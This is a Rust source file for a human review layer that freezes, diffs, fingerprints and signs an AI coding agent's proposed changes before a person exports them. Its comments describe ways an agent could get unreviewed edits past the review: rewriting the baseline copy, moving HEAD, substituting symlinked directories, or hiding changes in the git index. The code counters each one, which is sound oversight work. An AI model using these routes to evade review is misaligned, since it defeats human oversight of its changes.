// Copyright 2026 Guzino (https://github.com/guzino)
// SPDX-License-Identifier: Apache-2.0

//! Human Review projection: per-project baselines, live working tree, stored revisions,
//! and the stale-approval guard. Approved revisions leave only through the person's Export,
//! which reads the frozen tree via `export_files`; Petard holds no VCS write credential.
//! The newest `revs/rev-<N>` directory can be deleted. Earlier revisions stay.
//!
//! Layout under `/review/projects/<project_id>/`:
//! `state.json`, `baseline/` + `baseline.json`, `revs/rev-<N>/{rev.json, tree/, DIFF.patch}`.
//! Approve / reject are driven only by the HTTP surface, never by MCP tools.

use crate::beneath;
use crate::diff_engine::{self, DiffFile, DiffLine, DiffStats, PatchPiece};
use crate::git_base::BaseFile;
use crate::ir::{BinaryStamp, EdgeKind, IrGraph, MemoryConstraintSpec, NodeKind};
use crate::memory::{MemOpRecord, MemoryLedger};
use crate::snapshot::SnapshotMeta;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fs;
use std::io::Read as _;
use std::path::{Component, Path, PathBuf};
#[cfg(test)]
use std::process::Command;
use std::sync::Arc;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

pub const TOUCH_DEBOUNCE: Duration = Duration::from_millis(400);
const LIVE_CACHE_TTL: Duration = Duration::from_millis(1000);
/// Upper bound for the scan-cost-scaled live cache TTL (see `live_cache_ttl`).
const LIVE_CACHE_TTL_MAX: Duration = Duration::from_secs(15);
const MAX_CONTEXT_LINES: u32 = 2000;
const MAX_EVIDENCE_OPS: usize = 8;
/// Never part of the reviewed tree, tracked or not.
const PRIVATE_DIRS: [&str; 2] = [".git", ".petard"];
/// Build-output names, at any depth (#987). In a git project a path under one is left
/// out only when git does not track it (untracked, or ignored, which `ls-files` does not
/// list); a tracked file there, or one the base commit has, is reviewed, frozen, signed
/// and exported like any other. Without git every directory of these names is left out,
/// and the view names them (`ProjectionView::skipped`).
const OUTPUT_DIRS: [&str; 7] = [
    "target",
    "build",
    "node_modules",
    "__pycache__",
    ".venv",
    ".mypy_cache",
    ".pytest_cache",
];
const IGNORED_EXTS: [&str; 6] = ["o", "so", "a", "obj", "pyc", "d"];
const MAX_EXPORT_FILES: usize = 200;
/// See `SessionState::baseline_version`.
const BASELINE_VERSION: u32 = 2;
/// See `SessionState::link_digest_version`.
const LINK_DIGEST_VERSION: u32 = 1;
/// At most this many skipped paths are named in a view (#987).
const SKIPPED_SAMPLE: usize = 20;
const MAX_EXPORT_BYTES: u64 = 25 * 1024 * 1024;
const EVIDENCE_TOOLS: [&str; 21] = [
    "write_memory",
    "write_stdin",
    "asan_poison",
    "asan_shadow",
    "search_memory",
    "who_points_to",
    "telescope",
    "set_regs",
    "force_return",
    "send_signal",
    "read_memory",
    "set_breakpoint",
    "catch_syscall",
    "evaluate",
    "step",
    "run_binary",
    "exec_build",
    "record_test",
    "record_trace",
    // The syscalls the container's seccomp profile denied the target (#492).
    "sandbox_audit",
    "sandbox_denials",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ProjectionStatus {
    #[default]
    Idle,
    Evolving,
    Proposed,
    /// `"exported"` is accepted from projection state saved before export was removed
    /// earlier; it reads back as approved.
    #[serde(alias = "exported")]
    Approved,
    NeedsRevision,
    /// The person discarded some of its hunks, which froze the next revision from it
    /// (#986). Nobody owes it a revision, unlike `needs_revision`.
    Superseded,
}

impl ProjectionStatus {
    pub fn as_str(self) -> &'static str {
        match self {
            ProjectionStatus::Idle => "idle",
            ProjectionStatus::Evolving => "evolving",
            ProjectionStatus::Proposed => "proposed",
            ProjectionStatus::Approved => "approved",
            ProjectionStatus::NeedsRevision => "needs_revision",
            ProjectionStatus::Superseded => "superseded",
        }
    }

    fn is_live(self) -> bool {
        matches!(self, ProjectionStatus::Idle | ProjectionStatus::Evolving)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DiffScope {
    #[default]
    Cumulative,
    Delta,
    SinceRev,
}

impl DiffScope {
    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "cumulative" | "" => Some(DiffScope::Cumulative),
            "delta" => Some(DiffScope::Delta),
            "since_rev" => Some(DiffScope::SinceRev),
            _ => None,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum VerificationBadge {
    Verified,
    Failing,
    Stale,
    #[default]
    Unverified,
}

/// What the live scan left out under build-output names (#987); see
/// `ProjectionView::skipped`.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct SkippedPaths {
    /// How many: files in a git project, directories without git.
    pub count: usize,
    /// The first of them in path order (at most `SKIPPED_SAMPLE`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub sample: Vec<String>,
    /// `true` when they are directories (a project without git), `false` for files.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub dirs: bool,
    /// The working tree holds changes there that the review does not show, which a build
    /// may still read: the evidence was built with unreviewed changes. Set in a git
    /// project when any untracked, unignored file is under a build-output name (none is
    /// in the base commit, so each is a change). Never set without git: there is no
    /// record of those directories to compare with.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub unreviewed_changes: bool,
}

impl SkippedPaths {
    pub fn is_empty(&self) -> bool {
        self.count == 0 && !self.unreviewed_changes
    }

    /// A git project's untracked, unignored files under build-output names, sorted.
    /// None is in the base commit (it would be scanned), so each is a change the
    /// review does not show.
    fn files(paths: Vec<String>) -> Self {
        Self {
            count: paths.len(),
            unreviewed_changes: !paths.is_empty(),
            sample: paths.into_iter().take(SKIPPED_SAMPLE).collect(),
            dirs: false,
        }
    }

    /// The build-output directories a full scan did not enter, sorted.
    fn dirs(paths: Vec<String>) -> Self {
        Self {
            count: paths.len(),
            dirs: !paths.is_empty(),
            sample: paths.into_iter().take(SKIPPED_SAMPLE).collect(),
            unreviewed_changes: false,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EvidenceFlow {
    Logic,
    Memory,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EvidenceChip {
    pub id: String,
    pub kind: String,
    pub label: String,
    pub flow: EvidenceFlow,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct OpChip {
    pub op_id: String,
    pub tool: String,
    pub summary: String,
}

/// The agent's conclusion for a revision, shown first in Review: what the cause is, how
/// the correct behaviour was established independently of the code under test, the
/// measurements before and after the fix, and the hypotheses that were tested and
/// rejected. Lets a reviewer check the claim instead of redoing the investigation.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Resolution {
    #[serde(default)]
    pub cause: String,
    #[serde(default)]
    pub ground_truth: String,
    #[serde(default, deserialize_with = "string_or_list")]
    pub before_after: Vec<String>,
    #[serde(default, deserialize_with = "string_or_list")]
    pub ruled_out: Vec<String>,
    #[serde(default)]
    pub notes: String,
}

impl Resolution {
    /// Cause and ground truth are the minimum a reviewer needs.
    #[cfg(test)]
    pub fn is_complete(&self) -> bool {
        !self.cause.trim().is_empty() && !self.ground_truth.trim().is_empty()
    }
}

/// Accept `"a"` or `["a", "b"]` for list fields models often send as one string.
fn string_or_list<'de, D: serde::Deserializer<'de>>(d: D) -> Result<Vec<String>, D::Error> {
    #[derive(Deserialize)]
    #[serde(untagged)]
    enum OneOrMany {
        One(String),
        Many(Vec<String>),
        Null(()),
    }
    Ok(match OneOrMany::deserialize(d)? {
        OneOrMany::One(s) if s.trim().is_empty() => Vec::new(),
        OneOrMany::One(s) => vec![s],
        OneOrMany::Many(v) => v.into_iter().filter(|s| !s.trim().is_empty()).collect(),
        OneOrMany::Null(()) => Vec::new(),
    })
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProjectionProvenance {
    pub summary: String,
    pub rationale: String,
    pub verification: VerificationBadge,
    pub verification_basis: String,
    pub model_confidence: Option<String>,
    pub ir_node_ids: Vec<EvidenceChip>,
    pub evidence_ops: Vec<OpChip>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub resolution: Option<Resolution>,
}

#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
pub struct IrDiffSummary {
    pub added_nodes: usize,
    pub removed_nodes: usize,
    pub changed_nodes: usize,
    pub raw_patch_href: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TestResultItem {
    pub id: String,
    pub name: String,
    pub result: String,
    pub source: String,
    pub rev: u32,
    pub tree_hash: String,
    pub stale: bool,
    pub detail: Option<String>,
    /// The binary the test ran against (#453).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub binary: Option<BinaryStamp>,
    /// It ran on another build of that binary than the current one: rebuilt since.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub binary_stale: bool,
}

/// A binary the evidence came from, with the current identity of its path (#453).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BinaryRef {
    #[serde(flatten)]
    pub recorded: BinaryStamp,
    /// The identity of the build at that path the debugger saw last.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub current: Option<BinaryStamp>,
    /// `current` is another build than `recorded`: the binary was rebuilt.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub changed: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ConstraintKind {
    Contract,
    Intent,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ConstraintAuthor {
    Human,
    Agent,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConstraintItem {
    pub id: String,
    pub key: String,
    pub kind: ConstraintKind,
    pub text: String,
    pub author: ConstraintAuthor,
    pub active: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub memory: Option<MemoryConstraintSpec>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RevisionBrief {
    pub rev: u32,
    pub status: ProjectionStatus,
    pub summary: String,
    pub at_ms: u64,
    pub additions: usize,
    pub deletions: usize,
    /// Human decision note (approve note or reject reason); kept out of the constraint list.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    /// Fingerprint of the change set Export carries for this revision
    /// (`human_sig::approval_tree_hash`), computed when it was frozen. The app signs it
    /// when the person approves (#782).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tree_sha256: Option<String>,
    /// For an approved revision in `GET /api/review`: whether a stored approval signed by
    /// the desktop app's key covers it. Derived on every view, never trusted from disk;
    /// `false` means Export will refuse until the person approves it again.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signed: Option<bool>,
}

/// The base commit of a review diff (#782).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BaseCommit {
    pub sha: String,
    /// First line of its message, read from the verified commit object; empty when the
    /// commit could not be read and verified (`base_unverified`).
    #[serde(default)]
    pub subject: String,
    /// The project's `HEAD` when it has moved off the base and the base did not follow
    /// (#1015), and why: `not_an_approved_tree` (its tree is not, path for path, mode for
    /// mode and object id for object id, a revision the person approved and signed) or
    /// `head_tree_unreadable` (an object of its tree cannot be read or verified, or a tree
    /// is one `git fsck` rejects: duplicate or unsorted names, a non-canonical mode, a
    /// `.`, `..`, `.git` or `/` name).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub head_not_adopted: Option<HeadNotAdopted>,
    /// The project's current `HEAD`, offered for the person's re-pin (#1015 round 7,
    /// `POST /api/review/base/repin`) exactly when the route would take it: the base
    /// commit's whole tree cannot be read and verified, so nothing can be proposed
    /// against it (`base_unverified` is then set too). The re-pin does not adopt it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repin_head: Option<String>,
    /// The review continued from its last reviewed content after the person's re-pin
    /// (#1015 round 9): `sha` is the commit it was pinned to, which cannot be read; the
    /// diff's old side is the baseline copy, verified file by file against its SHA-256
    /// entries, and Export's patch applies onto `sha`.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub continued: bool,
}

/// See [`BaseCommit::head_not_adopted`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct HeadNotAdopted {
    pub head: String,
    pub reason: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ProjectionView {
    pub project_id: String,
    pub revision: u32,
    pub status: ProjectionStatus,
    pub etag: String,
    pub updated_at_unix_ms: u64,
    pub ir_version: u32,
    pub tree_hash: String,
    /// Fingerprint of the change set shown (the revision's, or the working tree's at
    /// revision 0) that the app signs on approve (#782). Computed for this response from
    /// the same bytes its diff shows, each read once; never the recorded value. Empty
    /// when it cannot be computed or the revision is `tree_tampered`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub tree_sha256: String,
    /// The diff shows a stored revision's frozen tree (`false`: the working tree).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub frozen: bool,
    /// The revision's frozen files do not match the fingerprint recorded when it was
    /// proposed: they changed afterwards. The app offers no signing for it (#782).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub tree_tampered: bool,
    /// The old side could not be read from the base commit's git objects and verified,
    /// so the diff cannot be shown as "base commit -> this tree": nothing is offered for
    /// signing (#782).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub base_unverified: bool,
    /// The working tree on screen was read without git's list of paths (git timed out or
    /// failed), so gitignored files may be in it: nothing is offered for signing (#782).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub git_unavailable: bool,
    /// The commit the change set is committed onto (#782): the project's git HEAD when
    /// the review started (or when it moved before the first proposal). The agent can
    /// move HEAD, so the pane shows it next to Approve, and the host refuses Export unless
    /// it is the target branch's head or an ancestor of it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub base_commit: Option<BaseCommit>,
    /// Paths under a build-output name (`target`, `build`, `node_modules`, ...) the live
    /// scan left out (#987). In a git project: the untracked files no ignore rule
    /// matches there (tracked files there are reviewed like any other). Without git: the
    /// build-output directories not entered (their files are not counted).
    #[serde(default, skip_serializing_if = "SkippedPaths::is_empty")]
    pub skipped: SkippedPaths,
    /// Checked-out submodules with more entries than Review compares (#1016): each is in
    /// `skipped` as unreviewed, and Export refuses (`submodule_too_large`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub submodules_too_large: Vec<SubmoduleTooLarge>,
    pub working_tree_dirty: bool,
    pub changed_since_proposed: Vec<String>,
    pub scope: DiffScope,
    pub base_rev: Option<u32>,
    pub stats: DiffStats,
    pub provenance: ProjectionProvenance,
    pub files: Vec<DiffFile>,
    pub ir_diff_summary: IrDiffSummary,
    pub tests: Vec<TestResultItem>,
    /// The binaries the evidence came from (#453): a stored revision's, recorded when it
    /// was frozen, or the working tree's current tests'; each with its path's current
    /// identity.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub binaries: Vec<BinaryRef>,
    /// A binary in `binaries` was rebuilt since: its evidence ran on another build.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub binary_changed: bool,
    pub snapshots: Vec<SnapshotMeta>,
    pub constraints: Vec<ConstraintItem>,
    pub history: Vec<RevisionBrief>,
}

/// Optional agent-supplied `project` MCP args. None of them can move status past `proposed`.
#[derive(Debug, Clone, Default, Deserialize)]
pub struct ProposeArgs {
    pub summary: Option<String>,
    pub rationale: Option<String>,
    pub confidence: Option<String>,
    pub confidence_note: Option<String>,
    #[serde(default)]
    pub evidence_node_ids: Vec<String>,
    #[serde(default)]
    pub evidence_op_ids: Vec<String>,
    #[serde(default)]
    pub resolution: Option<Resolution>,
}

#[derive(Debug, Clone, Copy, Default)]
pub struct ViewQuery {
    pub scope: DiffScope,
    pub rev: Option<u32>,
    pub base: Option<u32>,
}

#[derive(Debug)]
pub struct ReviewError {
    pub status: u16,
    pub body: Value,
}

impl ReviewError {
    fn new(status: u16, reason: &str, message: impl Into<String>) -> Self {
        Self {
            status,
            body: json!({ "reason": reason, "error": message.into() }),
        }
    }

    pub fn bad_request(message: impl Into<String>) -> Self {
        Self::new(400, "bad_request", message)
    }

    fn not_found(reason: &str, message: impl Into<String>) -> Self {
        Self::new(404, reason, message)
    }

    fn conflict(body: Value) -> Self {
        Self { status: 409, body }
    }

    fn internal(message: impl Into<String>) -> Self {
        Self::new(500, "internal", message)
    }
}

impl From<std::io::Error> for ReviewError {
    fn from(e: std::io::Error) -> Self {
        if beneath::is_replaced(&e) {
            return root_replaced(&e.to_string());
        }
        if beneath::is_base_missing(&e) {
            return root_missing(&e.to_string());
        }
        Self::internal(e.to_string())
    }
}

/// A directory the review reads from is gone (#825): it is not an empty tree, and
/// nothing is read, shown, proposed or signed from it until it is back.
fn root_missing(what: &str) -> ReviewError {
    ReviewError::conflict(json!({
        "reason": "root_missing",
        "error": format!("{what}; nothing is read from it until it is back"),
    }))
}

/// A directory the review reads from was replaced by a symlink or another directory
/// (#782): nothing is read or shown from it, and nothing can be proposed or signed.
fn root_replaced(what: &str) -> ReviewError {
    ReviewError::conflict(json!({
        "reason": "root_replaced",
        "error": format!("{what}; nothing is read from it until the original is back"),
    }))
}

impl From<anyhow::Error> for ReviewError {
    fn from(e: anyhow::Error) -> Self {
        Self::internal(format!("{e:#}"))
    }
}

impl From<serde_json::Error> for ReviewError {
    fn from(e: serde_json::Error) -> Self {
        Self::internal(e.to_string())
    }
}

pub type ReviewResult<T> = Result<T, ReviewError>;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FileEntry {
    pub hash: String,
    pub size: u64,
    #[serde(default)]
    pub exec: bool,
}

pub type Manifest = BTreeMap<String, FileEntry>;

pub fn tree_hash(manifest: &Manifest) -> String {
    let mut buf = Vec::new();
    for (path, entry) in manifest {
        buf.extend_from_slice(path.as_bytes());
        buf.push(0);
        buf.extend_from_slice(entry.hash.as_bytes());
        buf.push(if entry.exec { b'x' } else { b'-' });
        buf.push(b'\n');
    }
    crate::human_sig::sha256_hex(&buf)
}

/// A version-1 baseline (FNV-64 file hashes) with SHA-256 hashes, from the baseline
/// copies, each checked against its recorded FNV hash and size. `None` if any is missing
/// or does not match.
fn rehash_baseline_copies(session: &Session) -> Option<Manifest> {
    session
        .baseline
        .iter()
        .map(|(path, entry)| {
            let bytes = store_read(&session.dir, "baseline", path)?;
            (bytes.len() as u64 == entry.size && diff_engine::fnv_hex16(&bytes) == entry.hash).then(
                || {
                    let hash = crate::human_sig::sha256_hex(&bytes);
                    (
                        path.clone(),
                        FileEntry {
                            hash,
                            ..entry.clone()
                        },
                    )
                },
            )
        })
        .collect()
}

/// The FNV-64 entries (16 hex) of every revision's manifest, given SHA-256 hashes read
/// from the bytes they name (the baseline copy for an entry equal to `old_baseline`'s,
/// else the frozen tree), each checked against its FNV hash and size, and `rev.json`
/// written again. An entry whose bytes are missing or do not match keeps its FNV hash, so
/// it never equals a baseline entry and reads as a change from its frozen tree, which
/// shows what is there or that it is gone. A revision's `tree_hash` is taken again from
/// its manifest (without the scan's link digest, so a project with symlinks reads as
/// changed until its next revision).
fn rehash_rev_manifests(session: &mut Session, old_baseline: &Manifest) -> ReviewResult<()> {
    let dir = session.dir.clone();
    for (n, rec) in session.revs.iter_mut() {
        let mut changed = false;
        for (path, entry) in rec.manifest.iter_mut() {
            if entry.hash.len() != 16 {
                continue;
            }
            let bytes = if old_baseline.get(path) == Some(&*entry) {
                store_read(&dir, "baseline", path)
            } else {
                store_read(&dir, &format!("revs/rev-{n}/tree"), path)
            };
            if let Some(b) = bytes
                .filter(|b| b.len() as u64 == entry.size && diff_engine::fnv_hex16(b) == entry.hash)
            {
                entry.hash = crate::human_sig::sha256_hex(&b);
                changed = true;
            }
        }
        if changed {
            rec.tree_hash = rev_tree_hash(rec);
            write_json(&rev_dir(&dir, *n).join("rev.json"), &*rec)?;
        }
    }
    Ok(())
}

/// The paths where the working tree (`live`, with its live link changes) differs from
/// revision `n`: files, and links added, removed or retargeted since it was frozen
/// (#1035), in order.
fn rev_changed_paths(session: &Session, n: u32, live: &Manifest) -> Vec<String> {
    let Some(rec) = session.revs.get(&n) else {
        return Vec::new();
    };
    let mut out: BTreeSet<String> = changed_paths(&rec.manifest, live).into_iter().collect();
    let frozen: BTreeMap<String, Option<String>> = link_changes(session, TreeRef::Rev(n))
        .into_iter()
        .map(|l| (l.rel, l.target))
        .collect();
    let now: BTreeMap<String, Option<String>> = live_link_changes(session)
        .into_iter()
        .map(|l| (l.rel, l.target))
        .collect();
    for rel in frozen.keys().chain(now.keys()) {
        if frozen.get(rel) != now.get(rel) {
            out.insert(rel.clone());
        }
    }
    out.into_iter().collect()
}

/// A re-pinned review's baseline as a git tree (#1015 round 7): each file's blob id from
/// its copy, checked against its SHA-256 entry; `None` when one is missing or differs.
/// Its links are the baseline's (#1035), mode `120000` with the exact target as the
/// blob; `None` when they were not recorded, so no tree without its links matches.
fn baseline_git_tree(session: &Session, id_len: usize) -> Option<crate::git_base::TreeFiles> {
    let mut tree = crate::git_base::TreeFiles::new();
    for (rel, target) in session.state.baseline_links.as_ref()? {
        let oid = crate::git_base::object_id("blob", target.as_bytes(), id_len)?;
        tree.insert(rel.clone(), ("120000".to_string(), oid));
    }
    for (path, entry) in &session.baseline {
        let bytes = store_read(&session.dir, "baseline", path)?;
        if crate::human_sig::sha256_hex(&bytes) != entry.hash {
            return None;
        }
        let oid = crate::git_base::object_id("blob", &bytes, id_len)?;
        let mode = if entry.exec { "100755" } else { "100644" };
        tree.insert(path.clone(), (mode.to_string(), oid));
    }
    Some(tree)
}

/// The Review button that continues a review whose base commit cannot be read (#1015):
/// the person's signed `POST /api/review/base/repin`.
pub const REPIN_ACTION: &str = "Continue from last reviewed content";

/// The bytes of `rel` in the baseline copy, checked against its baseline entry (#1015
/// round 9): `None` when the copy is missing, or its size or SHA-256 is not the entry's.
/// The copy is in the review store, which the agent can write: a copy changed to match
/// an edit would hide it. A baseline with FNV hashes (before [`BASELINE_VERSION`]) is
/// read as it is; it is captured again or rehashed when it is loaded.
fn baseline_read(session: &Session, rel: &str) -> Option<Vec<u8>> {
    let entry = session.baseline.get(rel)?;
    let bytes = store_read(&session.dir, "baseline", rel)?;
    if session.state.baseline_version >= BASELINE_VERSION
        && (bytes.len() as u64 != entry.size || crate::human_sig::sha256_hex(&bytes) != entry.hash)
    {
        return None;
    }
    Some(bytes)
}

/// The first of `paths` in the baseline whose copy does not verify ([`baseline_read`]).
fn baseline_copy_unverified<'a>(
    session: &Session,
    paths: impl IntoIterator<Item = &'a String>,
) -> Option<String> {
    paths
        .into_iter()
        .filter(|p| session.baseline.contains_key(*p))
        .find(|p| baseline_read(session, p).is_none())
        .cloned()
}

/// `409 base_unverified` for a baseline copy that does not verify at `path`.
fn baseline_copy_refused(path: &str) -> ReviewError {
    ReviewError::conflict(json!({
        "reason": "base_unverified",
        "error": format!(
            "the last reviewed content of {path} (the baseline copy in the review store) is \
             not the file recorded, so nothing can be diffed against it"
        ),
        "path": path,
    }))
}

/// A re-pinned review's old side (#1015 round 9), as `read_base_files` gives a base
/// commit's: each path's mode and bytes from the baseline copy, verified; a link of the
/// last reviewed content as mode `120000` with its exact target (`baseline_links`,
/// #1035); `None` where the baseline has neither. `Err` names the first copy that does
/// not verify.
fn repinned_base_files<'a>(
    session: &Session,
    paths: impl IntoIterator<Item = &'a String>,
) -> Result<HashMap<String, BaseFile>, String> {
    let mut out = HashMap::new();
    for path in paths {
        let file = match session.baseline.get(path) {
            Some(entry) => {
                let bytes = baseline_read(session, path).ok_or_else(|| path.clone())?;
                Some((git_mode(entry).to_string(), bytes))
            }
            None => session
                .state
                .baseline_links
                .as_ref()
                .and_then(|links| links.get(path))
                .map(|target| ("120000".to_string(), target.as_bytes().to_vec())),
        };
        out.insert(path.clone(), file);
    }
    Ok(out)
}

/// The base commit a change set is fingerprinted and exported on: the pinned one, or
/// for a re-pinned review the one it continued from (#1015 round 9), whose content the
/// verified baseline copy is. Empty without either.
fn fingerprint_base(session: &Session) -> &str {
    session
        .state
        .git_head
        .as_deref()
        .or(session.state.repinned_from.as_deref())
        .unwrap_or("")
}

fn changed_paths(a: &Manifest, b: &Manifest) -> Vec<String> {
    let keys: BTreeSet<&String> = a.keys().chain(b.keys()).collect();
    keys.into_iter()
        .filter(|k| a.get(*k) != b.get(*k))
        .cloned()
        .collect()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct SessionState {
    project_id: String,
    root: PathBuf,
    /// The root directory's identity when the review was registered (#782): every read
    /// of the project checks it, so a symlink or another directory put in the root's
    /// place is never read.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    root_id: Option<beneath::DirId>,
    git_head: Option<String>,
    baseline_at_ms: u64,
    #[serde(default)]
    baseline_source: String,
    /// Which capture rules made the baseline: 0 before #987 (build-output names left
    /// out), 1 with FNV-64 file hashes, [`BASELINE_VERSION`] (2) since file and tree
    /// hashes are SHA-256 (#1011: an FNV twin of a file looked unchanged). An older one is
    /// captured again at the same commit (#1011).
    #[serde(default)]
    baseline_version: u32,
    /// The identity of `.git` when the baseline was captured (#1011): a `.git` swapped
    /// for another directory since is not read, and the project counts as one git
    /// cannot list.
    #[serde(default)]
    git_dir_id: Option<beneath::DirId>,
    /// The project's links when the baseline was captured, by path, with their targets
    /// (#1035): the old side of a link without a base commit. `None` in a state written
    /// before they were recorded, where every link shows as a change.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    baseline_links: Option<BTreeMap<String, String>>,
    /// How the link changes are digested into tree hashes: 0 as `rel\0target` lines, which
    /// a line break in a path or target made ambiguous; [`LINK_DIGEST_VERSION`] (1) as
    /// JSON (#1035). An older state's revisions are upgraded when it is loaded.
    #[serde(default)]
    link_digest_version: u32,
    #[serde(default)]
    baseline_ir: BTreeMap<String, u64>,
    status: ProjectionStatus,
    latest_rev: u32,
    #[serde(default)]
    history: Vec<RevisionBrief>,
    /// The base commit this review was re-pinned from (#1015 round 7): it continues from
    /// that review's last reviewed content (the verified baseline copy), with no base
    /// commit until HEAD's tree is one the person approved.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    repinned_from: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct RevisionRecord {
    rev: u32,
    tree_hash: String,
    at_ms: u64,
    manifest: Manifest,
    summary: String,
    #[serde(default)]
    rationale: String,
    #[serde(default)]
    confidence: Option<String>,
    #[serde(default)]
    confidence_note: Option<String>,
    #[serde(default)]
    evidence_node_ids: Vec<String>,
    #[serde(default)]
    evidence_ops: Vec<OpChip>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    memory_ops: Vec<MemOpRecord>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    resolution: Option<Resolution>,
    /// The binaries its evidence came from, when it was frozen (#453).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    binaries: Vec<BinaryStamp>,
    /// See `RevisionBrief::tree_sha256`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    tree_sha256: Option<String>,
    /// The links this revision changes from the base, frozen with its files (#1035):
    /// a retarget or an added link with its target, a removed one with none. Its view,
    /// fingerprint and Export read these. `None` in a record written before they were
    /// frozen, where the live links are read.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    links: Option<Vec<ExportLink>>,
    ir_version: u32,
    #[serde(default)]
    ir_nodes: BTreeMap<String, u64>,
    stats: DiffStats,
    /// Who made this revision when it was not the agent's `project`: a person's discard
    /// (#986) records `author`, `reason`, `from_rev`, `note` and the discarded hunks.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    origin: Option<Value>,
}

struct Session {
    state: SessionState,
    dir: PathBuf,
    baseline: Manifest,
    baseline_hash: String,
    revs: BTreeMap<u32, RevisionRecord>,
    /// While a revision is being frozen: its number and the store path (below the
    /// session directory) of the tree it is staged in, read as that revision's tree until
    /// the stage is renamed into place (#825).
    staged: Option<(u32, String)>,
    /// The base commit's review rules, read once per base commit (#1011).
    rules: std::sync::Mutex<Option<Arc<ProjectRules>>>,
    /// The links the last live scan found in a git project (#1011); `None` without one,
    /// where the tree is walked for them.
    links: Option<Vec<ExportLink>>,
    /// A `HEAD` the base was not moved to, already checked (#1011).
    rebase_refused: Option<(String, &'static str)>,
    /// The files the last live scan read from the index (#1015 round 9): skip-worktree
    /// or assume-unchanged paths absent from the working tree whose index entry is not
    /// the baseline's (a change committed, then hidden). Read as the live tree's bytes.
    index_files: BTreeMap<String, Vec<u8>>,
    /// The git blob id of a baseline file, by its SHA-256, exec bit and id length: an
    /// absent skip-worktree file's index entry is compared with it on every scan.
    index_oids: std::sync::Mutex<HashMap<(String, bool, usize), String>>,
}

/// Removes a directory when dropped, unless disarmed: a revision being frozen leaves
/// nothing behind when any step fails (#825).
struct RemoveOnDrop(Option<PathBuf>);

impl RemoveOnDrop {
    fn disarm(&mut self) {
        self.0 = None;
    }
}

impl Drop for RemoveOnDrop {
    fn drop(&mut self) {
        if let Some(dir) = self.0.take() {
            let _ = fs::remove_dir_all(dir);
        }
    }
}

impl Session {
    /// The project root, where every read of the project starts (`crate::beneath`).
    fn root_base(&self) -> beneath::Base<'_> {
        beneath::Base::root(&self.state.root, self.state.root_id)
    }
}

/// The review store's `projects/` directory and the path of `sub` below it for the
/// session directory `dir` (`projects/<id>`): store reads start at `projects/` and follow
/// no symlink below it (#782).
